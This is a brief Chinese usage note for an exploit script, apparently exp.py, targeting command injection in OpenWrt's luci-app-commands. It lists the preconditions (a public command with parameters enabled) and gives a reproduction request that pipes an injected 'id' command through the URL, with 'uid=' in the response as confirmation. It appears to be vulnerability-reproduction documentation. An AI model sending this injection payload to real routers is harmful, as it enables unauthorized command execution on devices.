用法：
    python exp.py http://TARGET [cmdid]
依赖：
    Python 3.8+，仅标准库
说明：
    前提是管理员在 luci-app-commands 配置了 public=1、param=1 的命令（默认未配置）。
    GET /cgi-bin/luci/command/<cmdid>/x|id，响应含 uid=... 即复现。
    详细链路与 Yakit 截图见同包 docx。
